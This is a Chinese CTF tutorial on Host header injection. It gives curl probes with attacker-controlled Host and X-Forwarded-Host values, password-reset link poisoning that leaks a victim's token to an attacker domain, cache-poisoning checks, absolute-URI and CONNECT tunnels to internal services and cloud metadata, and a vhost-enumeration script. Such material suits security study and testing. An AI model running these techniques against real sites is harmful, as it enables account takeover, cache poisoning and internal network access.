---
title: CTF Web - Host 头注入：虚拟主机、绝对 URI 与链接投毒
categories:
  - web
topics:
  - Host 头
  - 虚拟主机
  - 密码重置投毒
  - X-Forwarded-Host
  - 缓存投毒
  - 绝对 URI
signals:
  - Host
  - X-Forwarded-Host
  - 虚拟主机
  - 密码重置
  - 绝对 URI
load_when: 题目出现重置链接、重定向、虚拟主机路由或 CDN 回源，需要判断 Host/X-Forwarded-Host 是否被信任。
---

# CTF Web - Host 头注入：虚拟主机、绝对 URI 与链接投毒

> **适用版本**: Nginx 1.25+/Apache 2.4/Caddy 2.8、RFC 9112 绝对形式请求行、RFC 7239 `Forwarded`
> **最后更新**: 2026-12-14
> **覆盖**: Host 语义与生成位置、虚拟主机路由、密码重置链接投毒、X-Forwarded-Host 信任链、缓存键错位、绝对 URI 与 SSRF
> **参考**: RFC 9112、PortSwigger Host header attacks、Caddy/Nginx vhost 文档
> **边界**: 本文只写「Host 头被信任导致的注入与路由错位」；跨站请求伪造见 `knowledge/web-csrf.md`，缓存键与投毒体系见 `knowledge/web-cache-poisoning.md`，H2 降级里 `:authority` 与 `Host` 的冲突细节见 `knowledge/web-http2-desync.md`。

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 应用会生成绝对 URL：密码重置邮件、`Location` 重定向、`<base href>`、`og:url`、`Content-Location`、RSS 里的自链接。
- 前端是 CDN/反代，后端框架用 `Host` 或 `X-Forwarded-Host` 拼链接；`Django ALLOWED_HOSTS`、`Rails host_authorization`、`Spring ForwardedHeaderFilter` 的配置未知。
- 题目给了一个「邮件接收箱」或「admin 会点链接」的 bot——典型的 Host 投毒利用场景。
- 响应里有 `Vary: Host` 缺失但内容随 Host 变化，或 CDN 缓存了带攻击者 Host 的页面。

### 5 分钟检查清单

```bash
# 1. Host 是否被回显
curl -sk -H 'Host: evil.test' https://target/ -D- -o /dev/null | grep -i -E 'location|content-location'
curl -sk -H 'Host: evil.test' https://target/ | grep -i -E 'evil\.test|canonical|base href'

# 2. 绝对 URI 形式
curl -sk --request-target 'http://evil.test/' https://target/ -D- -o /dev/null

# 3. 常见转发头
for h in X-Forwarded-Host X-Host X-Original-Host Forwarded; do
  printf '%s: ' "$h"; curl -sk -H "$h: evil.test" https://target/ -D- -o /dev/null | grep -ci 'evil\.test'
done
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| 响应 `Location` 里出现 `evil.test` | 应用用 Host 拼绝对 URL，可投毒 |
| 页面 `<base href>` 指向 `evil.test` | 同上，且能劫持所有相对链接 |
| 换 Host 后返回另一个站点的内容 | 虚拟主机路由按 Host 匹配，可打到内部 vhost |
| `X-Forwarded-Host` 覆盖生效但 `Host` 不生效 | 框架信任转发头，攻击面在反代配置 |
| 换 Host 返回 400/421 | 有 `ALLOWED_HOSTS`/`trusted hosts` 校验 |
| CDN 返回的页面里含攻击者域名且 `x-cache: HIT` | 缓存键不含 Host，投毒可持久化 |

## 核心知识点

### 1. Host 的语义与三个生成位置

HTTP/1.1 里目标地址有三种写法，Host 的来源因此有三个：

| 写法 | 示例 | Host 来自哪里 | 谁生成 |
| --- | --- | --- | --- |
| origin-form | `GET /path HTTP/1.1` + `Host: a.com` | `Host` 头 | 客户端 |
| absolute-form（代理） | `GET http://a.com/path HTTP/1.1` | 请求行里的 authority，`Host` 可缺省 | 客户端/代理 |
| authority-form（CONNECT） | `CONNECT a.com:443 HTTP/1.1` | 请求行 | 客户端 |
| HTTP/2 | `:method`/`:scheme`/`:authority`/`:path` | `:authority`（`Host` 若存在应被忽略） | 客户端 |

RFC 9112 §3.2.2 要求：客户端发 origin-form 时必须带 `Host`；发 absolute-form 时 `Host` 必须与 URI 的 authority 一致（不一致时服务端应以 URI 为准）。现实里大量反代只解析 absolute-form 的路径部分、再用 `Host` 拼回绝对 URL，于是「请求行里的 authority」和「Host 头」谁生效就成了实现差异——这就是 Host 注入的第一层缝隙。

做题时先确认目标接受哪种形式：`curl --request-target 'http://evil.test/'` 对应 absolute-form；如果响应里出现 `evil.test`，说明后端用请求行 authority 拼链接；如果只有 `Host: evil.test` 生效，说明它读的是头。

HTTP/2 的优先级规则更明确：RFC 9113 §8.3.1 规定，若 `:authority` 不存在则回落到 `Host`；若两者同时存在且不一致，服务端应视为畸形请求（多数实现直接 400，少数以 `:authority` 为准）。这条规则在降级场景里被利用得最多——前端按 `:authority` 路由、后端按 `Host` 生成链接，同一请求在两个组件眼里是不同主机。要在 CTF 里复现，用 `nghttp` 而不是 curl，因为 curl 在 H2 下会把 `:authority` 和 `Host` 强行对齐：

```bash
nghttp -H ':authority: evil.test' -H 'host: target.test' https://target/ -v
```

HTTP/1.1 里还有两个边界：一是缺 `Host` 时 RFC 9112 要求服务端回 400，但很多老实现补成空串继续处理，于是空 Host 能绕过只比对非空值的白名单；二是 `Host` 允许携带端口，而应用层取 `request.host` 时是否去掉端口因框架而异，`Host: target.test:evil` 这类畸形值可能在路由层被截断成 `target.test`、在链接生成层被原样拼接。判定方法是逐步变形并观察回显：`target.test`、`TARGET.TEST`、`target.test.`、`target.test:443`、`target.test@evil.test` 各发一次，看哪一形态既通过校验又保留攻击者可控部分。

### 2. 虚拟主机路由与 Host 混淆

虚拟主机（vhost）按 `Host` 选 server block。Nginx 的匹配顺序是「精确名 → 前导通配 → 后置通配 → 正则 → `default_server`」；Apache 是「`ServerName`/`ServerAlias` 精确匹配 → `_default_`」；Caddy 用 host matcher，未匹配时回落到无 host 的站点。匹配失败时**落到默认站点**，这本身就是一个信息泄露点（能看到内部管理站的登录页）。

| 后端 | 未匹配 Host 的行为 | 可利用点 |
| --- | --- | --- |
| Nginx 无 `default_server` | 用第一个 server block | 常是主站，无收益 |
| Nginx 有 `default_server` 指向内部站 | 返回内部站 | 直接读内部页面 |
| Apache `_default_` | 返回第一个 vhost | 同上 |
| Caddy 无 host matcher | 返回 404 或默认站 | 观察指纹 |
| 云 LB（ALB/CLB） | 按 listener 规则，可能返回固定 404 | 需要绕规则 |

CTF 里的常见形态：题目给 `http://target/`，但内部有一个 `admin.target.local` 只监听 127.0.0.1。把 `Host: admin.target.local` 发到公网入口，反代若按 Host 回源，就能访问内部站。判定方法是用字典枚举 vhost：

```bash
for h in admin internal api localhost 127.0.0.1 admin.target.local; do
  printf '%-22s ' "$h"
  curl -sk -H "Host: $h" https://target/ -o /dev/null -w '%{http_code} %{size_download}\n'
done
```

响应长度与状态码的跳变就是候选。注意 403 也可能是命中（vhost 存在但限制来源），要用 `curl -v` 看 `Server` 头变化。

通配符的语义值得单列，因为它是白名单绕过的高发区：Nginx 的 `.target.com` 只匹配**恰好一级**子域（`a.target.com` 命中，`a.b.target.com` 不命中），`www.target.*` 匹配任意顶级域，正则 vhost 按书写顺序首个命中即停。Apache 的 `ServerAlias *.target.com` 是后缀通配，包含多级。Caddy 的 host matcher 默认按字面比较，`*.target.com` 只匹配一级。做题时如果看到「只允许 `*.target.com`」，就要判断允许几级：能注册/接管 `a.b.target.com` 还是只能 `x.target.com`。

Host 与 TLS SNI 是两条独立通道。反代可能按 SNI 选证书、按 Host 选 server block，两者不一致时行为分裂：`curl --resolve evil.test:443:1.2.3.4 https://evil.test/ -H 'Host: target.test'` 让 SNI 是 `evil.test`、HTTP 层 Host 是 `target.test`。若响应是该 evil 站的内容，说明路由看 SNI；若返回 target 的内容，说明看 Host。云 LB 常按 SNI 选证书但不改路由，于是「证书错但内容对」本身就是一条信息。

默认 vhost 的判定：连续发两个不存在的 Host，若响应完全相同且 `Server` 头一致，说明落到了同一个默认站；再对比正常 Host 的响应，若两者内容不同，默认站就是内部站，直接扫它的 `/admin`、`/server-status`、`/.git/config`。

### 3. 密码重置链接投毒

应用生成重置链接时若用请求里的 Host，攻击者就能让邮件里的链接指向自己的域：

```text
POST /forgot-password  Host: attacker.test
email=victim@target.test
→ 邮件正文：https://attacker.test/reset?token=SECRET
```

受害者点开链接，token 就通过 `Referer` 或页面脚本泄露给攻击者。防御方要么用固定 `SITE_URL`，要么在 `ALLOWED_HOSTS` 里白名单。

CTF 变形很多：题目给一个「查看邮件」的接口，让你提交邮箱后读出邮件正文；只要正文里的域名是你控制的，就说明 Host 被信任。变体还包括：

| 生成点 | 注入头 | 观察 |
| --- | --- | --- |
| 重置邮件 | `Host` / `X-Forwarded-Host` | 邮件正文链接域 |
| 邀请链接 | 同上 | 邀请 URL |
| OAuth 回调 | 同上 | `redirect_uri` 被拼进 `state` 或错误页 |
| 分享链接 | 同上 | 分享页 `og:url` |
| 支付回调 | 同上 | 回调地址 |

注意 `X-Forwarded-Host` 常被框架优先采用（Rails、Django 的 `USE_X_FORWARDED_HOST`、Spring 的 `ForwardedHeaderFilter`），有时 `Host` 不生效但它生效。逐个试，别只试一个。

框架的「用哪个头拼链接」是决定性细节，做题前先看指纹：

| 框架/中间件 | 默认取哪个头 | 打开开关后 |
| --- | --- | --- |
| Django | `Host`，且必须在 `ALLOWED_HOSTS` | `USE_X_FORWARDED_HOST=True` 改读 XFH，白名单仍生效 |
| Rails | `request.host` 读 `Host`/XFH | `config.hosts` 为空则全部放行（开发态） |
| Spring Boot | `Host` | `server.forward-headers-strategy=framework` 时读 XFH/Forwarded |
| Express | `req.hostname` 读 Host | `trust proxy` 打开后读 XFH 最左值 |
| Laravel | `Host`，`TrustProxies` 控制信任 | 信任后 `getSchemeAndHttpHost()` 用 XFH |
| Caddy `reverse_proxy` | 默认**保留**原 Host | 显式 `header_up Host {upstream_hostport}` 才改 |
| Nginx `proxy_set_header Host $host` | 用 server_name 覆盖 | 若配 `$http_host` 则透传客户端值 |

重置 token 泄露的通道不止点击：邮件客户端与浏览器的预取（`X-Prefetch`、Chrome 的地址栏预读）、页面里的 `<link rel=prefetch>`、安全扫描器自动访问、以及反代把完整 URL 写进 `Referer` 再跳到第三方资源。CTF 里若 bot 会打开链接，通常还会带一个「只允许内网访问」的 flag 页，所以攻击者服务器只需记录请求头即可。

还有一个容易忽略的点：token 往往与 Host 绑定（生成时把 Host 存进 token 的 claims，校验时比对）。这种情况下链接投毒拿到的 token 在攻击者域上不可用，但可以改用「先投毒、再让 bot 在目标域内打开一个含 `<form action=evil>` 的页面」的组合拳，把 Host 注入转成 CSRF 式的凭据外带。

### 4. X-Forwarded-Host 与 Forwarded 的信任链

代理链上「谁可以覆盖 Host」取决于信任配置，常见的有四层：

| 头 | 语义 | 被谁读取 | 覆盖方式 |
| --- | --- | --- | --- |
| `Host` | 请求目标主机 | 所有服务端 | 直接改 |
| `X-Forwarded-Host` | 原始 Host | 框架/应用层 | 追加或覆盖，取决于代理 |
| `Forwarded: host=` | RFC 7239 标准形式 | 少数框架 | 需完整语法 |
| `X-Original-Host` / `X-Host` | 非标准 | 部分网关 | 直接改 |
| `X-Forwarded-Server` | 中间件主机名 | 日志/审计 | 影响日志而非路由 |

关键问题是**代理是否在入口剥离这些头**。正确配置是入口处 `proxy_set_header X-Forwarded-Host $host`（覆盖），错误配置是 `$http_x_forwarded_host`（透传）。CTF 里如果能覆盖，往往同时影响「路由」和「链接生成」，一条请求两个收益。

多级代理的语义更绕：`X-Forwarded-For` 是逗号列表、最左是客户端；`X-Forwarded-Host` 通常是单值，但有的实现会追加成 `a.com, evil.test`，框架取第一个还是最后一个又是实现差异。判定时发两个值，看响应里保留哪个。

`Forwarded`（RFC 7239）的语法是分号分隔的参数组、逗号分隔的多个元素：`Forwarded: for=1.1.1.1;host=a.com, for=2.2.2.2;host=evil.test`。规范说接收方应使用**最左**的元素（最靠近客户端），但实现里既有取最左也有取最右，还有只解析第一个元素、忽略后续的。这就给了「把恶意元素塞在列表里」的空间：如果代理剥离不可靠，攻击者可以在自己发的那段里放 `host=evil.test`，同时保留合法元素，让取右的实现读到恶意值。

`X-Forwarded-Proto` 与 `X-Forwarded-Port` 虽不直接决定路由，却决定重定向的绝对地址：应用认为自己是 http 时，会把 `https://target/x` 重定向成 `http://target/x`，形成降级循环；反过来若攻击者能注入 `X-Forwarded-Proto: https` 而实际是 http，会让应用生成 `https://` 链接。配合 Host 注入，重定向的完整 authority 就完全由攻击者控制。

云厂商的行为差异要背下来：AWS ALB 默认保留客户端 `Host` 并在 `X-Forwarded-Host` 里复制原 Host，所以客户端自己发的 XFH 会被覆盖（攻击面消失）；但有 `routing.http.xff_header_processing.mode=preserve` 时保留客户端值。Cloudflare 会把 `Host` 透传给源站并在 `CF-Connecting-IP` 里放真实 IP，自带的 `X-Forwarded-Host` 也是覆盖语义。做题时先看响应头里有没有 `x-amz-cf-id`、`cf-ray`、`x-served-by` 判断链路。

### 5. 缓存键错位与投毒持久化

CDN/反代缓存键通常包含 `Host`，但不总是。三种配置会导致投毒：

| 配置 | 缓存键 | 后果 |
| --- | --- | --- |
| 默认 | `scheme + host + path` | 安全，攻击者只能污染自己的 host |
| `proxy_cache_key $uri`（Nginx） | 只有路径 | 攻击者用自己的 Host 污染共享路径 |
| CDN 忽略 Host（按 origin 回源） | 路径 + 查询 | 同上，且影响所有租户 |
| `Vary: Host` 缺失 | 取决于实现 | 缓存把 A host 的响应给 B host |

投毒步骤：先用自己的域名解析到目标 IP（或直接 `-H 'Host: evil.test'`），请求一个可缓存的页面，让响应里带上 `evil.test`（例如 `Location`、`<base>`、`og:url`），然后在正常域名下请求同一路径，若拿到带 `evil.test` 的缓存副本，投毒成立。判定命令：

```bash
curl -sk -H 'Host: evil.test' https://target/page -o /dev/null -D-
curl -sk https://target/page -D- | grep -i 'evil\.test' && echo POISONED
```

注意 `x-cache`/`cf-cache-status` 只是提示，真正的判据是「正常请求拿到攻击者内容」。另外，很多 CDN 对错误页也缓存，用 404 页面投毒更隐蔽。

缓存的准入规则决定了投毒面：默认只缓存 `GET`/`HEAD`、只缓存 200/301/404 等少数状态码、带 `Set-Cookie` 的响应通常不缓存（除非显式配置）。这意味着投毒要挑「无 Cookie、无认证、200」的页面，同时该页面必须由 Host 参与渲染。反过来，如果页面需要登录才有 Host 渲染，缓存层一般不会存，投毒链就断在前半段。

判定缓存键是否包含 Host 有一个干净的方法：用同一路径、两个不同 Host 各请求两次，记录 `x-cache` 从 `MISS` 变 `HIT` 的过程。若第二次（不同 Host）返回 `HIT` 且内容是第一个 Host 的，键不含 Host；若两次都 `MISS`，键含 Host；若第二次 `HIT` 但内容是自己的，键含 Host 且命中了自己的副本。再用 `Age` 头确认命中时长，`Age: 0` 的 `HIT` 可能是边缘节点本地缓存。

投毒与缓存欺骗的边界要分清：本文是「用 Host 改变响应、再让别的 Host 命中」，缓存欺骗是「用路径后缀让私有页面被公共缓存」（见 `knowledge/web-cache-deception.md`）。两者可以叠加——先用 Host 让页面渲染攻击者内容，再用路径后缀让缓存键忽略认证区分，一步拿两份收益。

### 6. 绝对 URI、SSRF 与内部路由

当反向代理或框架接受 absolute-form 请求行时，Host 注入会升级成 SSRF 的变体：请求行里的 authority 被拿去发下一跳请求。

| 组件 | 对 absolute-form 的处理 | 风险 |
| --- | --- | --- |
| Nginx `proxy_pass http://backend` | 用 `$uri` 重写，忽略请求行 authority | 低 |
| Apache `mod_proxy` | 可配置 `ProxyRequests On` 时转发 | 高（开放代理） |
| Squid/企业代理 | 按请求行转发 | 高 |
| Spring `RestTemplate` 拼 URL | 取决于代码 | 中 |
| Node `http-proxy` | 默认用 `req.url`（含绝对形式） | 高 |

判定开放代理的经典请求是向目标发 `GET http://127.0.0.1:8080/ HTTP/1.1`，看它是否代为请求。若目标同时是云环境，authority 可以指向元数据地址（`169.254.169.254`），这就是 SSRF。CTF 里常见「题目给一个 URL 抓取功能」，此时 Host 面与 SSRF 面重合，先用 `Host` 探路由，再用绝对 URI 探出网。

CONNECT 是另一条常被忘记的通道：`CONNECT 127.0.0.1:6379 HTTP/1.1` 若被接受，代理会建立到内部 Redis 的隧道，之后可以直接发 RESP 命令；`CONNECT` 被拒但 `GET http://...` 可用时，用绝对 URI 打只支持 HTTP 的内部服务（Grafana、Prometheus、Elasticsearch）。判定命令：

```bash
printf 'CONNECT 127.0.0.1:6379 HTTP/1.1\r\nHost: 127.0.0.1:6379\r\n\r\n' | openssl s_client -quiet -connect target:443
```

注意「链接抓取」类功能（预览、头像拉取、Webhook 测试）往往由后端用 `requests` 发请求，而不是反代转发。这类功能对 Host 的信任表现为：它抓 `http://attacker/` 时把自己的 `Host` 改成目标域、把 `X-Forwarded-*` 换成内部信息；反过来，它也可能把用户提交的 URL 的 authority 直接当 Host 用，于是攻击者能控制后端「看到」的主机名，绕过只按 Host 做的 SSRF 黑名单。判定方法是在自己服务器上起 `nc -l`，看抓取请求里带的是哪个 Host。

还有一条与走私的边界：H2 降级时 `:authority` 与 `Host` 的取舍会改变后端路由（见 `knowledge/web-http2-desync.md`），但那是协议转换问题；本文的 Host 注入是应用层信任问题。两者可以叠加：用 H2 的 `:authority` 控制路由、用 `Host` 控制链接生成。

## 攻击链与解题流程

### Step 1：确认 Host 是否被回显

**前置条件**：目标可访问；知道哪些页面会生成绝对 URL（登录、重置、分享、错误页）。

**命令**：

```bash
for p in / /login /forgot /share /404; do
  printf '%-8s ' "$p"
  curl -sk -H 'Host: evil.test' "https://target$p" | grep -c 'evil\.test'
done
```

**预期输出**：某个页面里出现 `evil.test` 的次数 > 0，说明该页面用 Host 拼链接；重点看 `href`、`action`、`Location`、`<base>`。

**失败分支**：

- 现象：全部 0 → 原因：应用用固定 `SITE_URL` 或白名单 → 下一步：改试 `X-Forwarded-Host` 与绝对 URI 形式。
- 现象：返回 400 `Invalid host header` → 原因：有 trusted hosts 校验 → 下一步：找白名单里的域（子域、`localhost`、IP）。

### Step 2：找可控制 Host 的入口

**前置条件**：确认某个功能会生成链接；知道请求走的代理层。

**命令**：

```bash
# 三种入口分别试
curl -sk -H 'Host: evil.test' https://target/forgot -d 'email=a@b.c' -D-
curl -sk -H 'X-Forwarded-Host: evil.test' https://target/forgot -d 'email=a@b.c' -D-
curl -sk --request-target 'http://evil.test/forgot' https://target/ -d 'email=a@b.c' -D-
```

**预期输出**：响应或邮件正文里出现 `evil.test`。若邮件不可见，找「查看已发送邮件」的调试接口，或让 bot 读取。

**失败分支**：

- 现象：三种都无效 → 原因：入口代理统一覆盖了这些头 → 下一步：找直接暴露的后端端口（`8080`/`5000`）。
- 现象：`X-Forwarded-Host` 生效但 `Host` 被 400 → 原因：有 host 白名单但信任转发头 → 下一步：用 XFH 打链接投毒。

### Step 3：枚举内部 vhost

**前置条件**：目标是多租户或给了内部域名线索（证书 SAN、DNS、JS 里的 API 域名）。

**命令**：

```bash
for h in admin internal intranet api-dev staging localhost 127.0.0.1; do
  code=$(curl -sk -H "Host: $h" https://target/ -o /dev/null -w '%{http_code}')
  size=$(curl -sk -H "Host: $h" https://target/ -o /dev/null -w '%{size_download}')
  echo "$h $code $size"
done
```

**预期输出**：某个 Host 返回与主站不同的状态码/长度/`Server` 头，说明命中另一个 vhost；再请求其 `/admin`、`/flag`。

**失败分支**：

- 现象：全部相同 → 原因：入口只配了一个 server block → 下一步：改看 SNI（`--resolve` + 不同证书）或端口扫描。
- 现象：全部 404 → 原因：CDN 层拦了未知 Host → 下一步：改用 `--resolve` 直连源站 IP。

### Step 4：验证链接投毒是否可用

**前置条件**：找到会外发链接的功能；Host 可控制。

**命令**：

```bash
# 触发重置，读回邮件（题目常给 /mail 或 /debug/mails）
curl -sk -H 'Host: evil.test' https://target/forgot -d 'email=victim@target.test'
curl -sk https://target/debug/mails | grep -o 'https://[^" ]*reset[^" ]*'
```

**预期输出**：邮件里的重置链接以 `https://evil.test/` 开头；若 bot 会点链接，就能在攻击者服务器上收到带 token 的请求。

**失败分支**：

- 现象：链接是 `https://target/...` → 原因：应用用配置的基址 → 下一步：转 Step 5 的缓存投毒或子域接管。
- 现象：邮件发不出 → 原因：SMTP 未配置 → 下一步：找「预览邮件」的渲染接口，通常不需要真发。

### Step 5：投毒缓存或串联 SSRF

**前置条件**：目标有 CDN；或应用会抓取 URL。

**命令**：

```bash
# 缓存投毒验证
curl -sk -H 'Host: evil.test' https://target/page -D- -o /dev/null
curl -sk https://target/page -D- | grep -i 'evil\.test'

# 绝对 URI SSRF 探测
curl -sk --request-target 'http://127.0.0.1:8080/health' https://target/ -D- -o /dev/null
```

**预期输出**：第二次请求拿到含 `evil.test` 的缓存副本（投毒成功），或 SSRF 返回内部服务响应。若 `x-cache: HIT` 且内容已污染，立即用正常 UA 复核。

**失败分支**：

- 现象：缓存键包含 Host，无法跨域污染 → 原因：CDN 默认配置 → 下一步：改找 `Vary` 缺失的页面或同租户子域。
- 现象：绝对 URI 被 400 → 原因：代理只接受 origin-form → 下一步：改 CONNECT 或 WebSocket 升级路径。

## 常见变体与绕过

- **重复 Host**：发两个 `Host` 头，观察后端取第一个还是最后一个。
- **端口注入**：`Host: target.com:evil`、`Host: target.com:443@evil.test`。
- **大小写与末尾点**：`Host: TARGET.COM.` 绕过大小写敏感的白名单。
- **`X-Forwarded-Host` 多个值**：`a.com, evil.test`，框架取首/取末差异。
- **`Forwarded: host=evil.test;proto=https`**：RFC 7239 形式，部分框架只认它。
- **绝对 URI**：`GET http://evil.test/ HTTP/1.1`。
- **`X-Original-URL`/`X-Rewrite-URL`**：部分框架用它改路径，配合 Host 使用。
- **SNI 与 Host 不一致**：`--resolve evil.test:443:target` 让 TLS SNI 是 evil、Host 是 target。
- **子域接管**：白名单允许 `*.target.com`，接管一个子域即可通过校验。
- **默认 vhost 回落**：未匹配 Host 落到内部站。
- **缓存键不含 Host**：一个恶意 Host 污染全站路径。
- **`Host` 进日志注入**：CRLF 进访问日志，用于日志伪造或 XSS（管理面板）。

## 工具与脚本模板

- **curl**：`-H 'Host:'`、`--request-target`、`--resolve` 三种入口。
- **Burp Suite**：Repeater 改 Host、Intruder 枚举 vhost。
- **ffuf**：`-H "Host: FUZZ.target.com"` 做 vhost 枚举。
- **gobuster vhost**：专门的 vhost 爆破模式。
- **nmap** `http-vhosts`：NSE 脚本枚举。
- **`hosthunter`**：Host 头注入与开放重定向检测。
- **`interactsh`**：接收投毒链接的回连。
- **`mitmproxy`**：观察反代是否改写了 Host。
- **`vhostscan`**：多目标 vhost 扫描。
- **自写 Python**：见下，批量比对状态码与长度。

```python
#!/usr/bin/env python3
"""只读枚举：用不同 Host 请求同一路径，报告状态码/长度差异。"""
import sys, urllib.request

def probe(base: str, hosts: list[str]) -> None:
    seen = {}
    for h in hosts:
        req = urllib.request.Request(base, headers={"Host": h, "User-Agent": "vhost-probe"})
        try:
            with urllib.request.urlopen(req, timeout=6) as r:
                key = (r.status, r.headers.get("Server"), len(r.read(2048)))
        except Exception as e:  # noqa: BLE001
            key = (getattr(e, "code", "ERR"), None, 0)
        seen.setdefault(key, []).append(h)
        print(f"{h:24s} {key}")
    print("\n按响应分组：")
    for k, v in seen.items():
        print(f"  {k}: {v}")

if __name__ == "__main__":
    probe(sys.argv[1], sys.argv[2:])
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 只改 `Host` 不改 SNI | TLS 层就 mismatch，请求没到应用 | 用 `--resolve` 同时改 SNI 与 Host |
| 忽略 `X-Forwarded-Host` | 以为不可注入，实际框架只读它 | 三个头都试 |
| 把 403 当不可用 | vhost 存在但限制来源 | 看 `Server`/长度差异，换路径再试 |
| 用 `-I` 测 POST 功能 | HEAD 不触发邮件逻辑 | 用 `-X POST -d` |
| 缓存投毒没复核 | `x-cache: HIT` 但不是自己的内容 | 用正常 UA 再请求一次比对 |
| 忘记 `Vary` | 以为投毒成功，其实是自己的连接 | 换浏览器/清缓存复核 |
| Host 白名单用后缀匹配 | `target.com.evil.test` 通过 | 构造后缀域验证 |
| 绝对 URI 被 curl 重写 | curl 默认用 origin-form | 用 `--request-target` |
| 忽略端口与末尾点 | 白名单只比主机名 | 加 `:443`、末尾 `.` 再试 |

## 进阶方向

- 与 HTTP/2 `:authority` 降级组合（`knowledge/web-http2-desync.md`）。
- 缓存投毒体系化（`knowledge/web-cache-poisoning.md`）。
- 子域接管 + 白名单后缀绕过。
- 云环境元数据 SSRF 与 Host 的组合。
- 邮件头注入（`Host` 进 `Message-ID`/`Return-Path`）。

## 参考来源

- [RFC 9112 - HTTP/1.1 Message Syntax（absolute-form 与 Host）](https://www.rfc-editor.org/rfc/rfc9112.html) — 访问于 2026-12-14
- [RFC 7239 - Forwarded HTTP Extension](https://www.rfc-editor.org/rfc/rfc7239.html) — 访问于 2026-12-14
- [PortSwigger - Host header attacks](https://portswigger.net/web-security/host-header) — 访问于 2026-12-14
- [Nginx - server_name 匹配顺序](https://nginx.org/en/docs/http/server_names.html) — 访问于 2026-12-14
- [Apache - Name-based Virtual Hosts](https://httpd.apache.org/docs/2.4/vhosts/name-based.html) — 访问于 2026-12-14
- [Django - ALLOWED_HOSTS](https://docs.djangoproject.com/en/5.0/ref/settings/#allowed-hosts) — 访问于 2026-12-14
- [Rails - host authorization](https://guides.rubyonrails.org/configuring.html#actiondispatch-hostauthorization) — 访问于 2026-12-14
- [OWASP - Host Header Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/17-Testing_for_Host_Header_Injection) — 访问于 2026-12-14
